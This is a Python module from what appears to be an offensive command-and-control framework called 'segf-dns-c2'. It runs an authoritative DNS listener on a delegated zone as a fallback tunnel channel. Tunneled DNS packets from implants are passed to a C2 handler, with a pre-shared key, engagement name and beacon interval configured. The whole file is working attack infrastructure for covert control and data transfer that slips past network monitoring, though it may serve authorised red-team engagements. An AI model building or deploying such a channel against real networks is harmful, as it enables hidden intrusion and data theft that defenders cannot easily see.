"""DNS TXT fallback channel: authoritative server bound to a delegated zone."""
from __future__ import annotations

import argparse
import sys

from ..db import Store
from ..net.dns import DnsTunnelServer
from ..util import log


def serve(store: Store, c2, bind: str = "0.0.0.0", port: int = 53, zone: str = "") -> None:
    def handler(payload, peer):
        reply = c2.handle_dns(payload, peer)
        log().info("dns-c2", "tunnel packet", peer=peer[0] if peer else "", reply=bool(reply))
        return reply

    srv = DnsTunnelServer(bind=bind, port=port, handler=handler, zone=zone)
    log().info("dns-c2", f"authoritative listener on udp/{port}")
    srv.serve_forever()


def main(argv: list[str] | None = None) -> int:
    from .protocol import psk_from
    from .server import C2, build_parser as c2_parser

    p = c2_parser()
    p.prog = "segf-dns-c2"
    p.add_argument("--bind", default="0.0.0.0")
    p.add_argument("--dns-port", type=int, default=53)
    p.add_argument("--zone", default="", help="delegated tunnel zone, e.g. t.example.com")
    args = p.parse_args(argv)
    store = Store(args.db)
    c2 = C2(store, psk_from(args.psk),
            engagement=args.engagement, interval=args.interval)
    try:
        serve(store, c2, args.bind, args.dns_port, zone=args.zone)
    except KeyboardInterrupt:
        pass
    except PermissionError:
        print("binding udp/53 requires root/administrator", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    sys.exit(main())
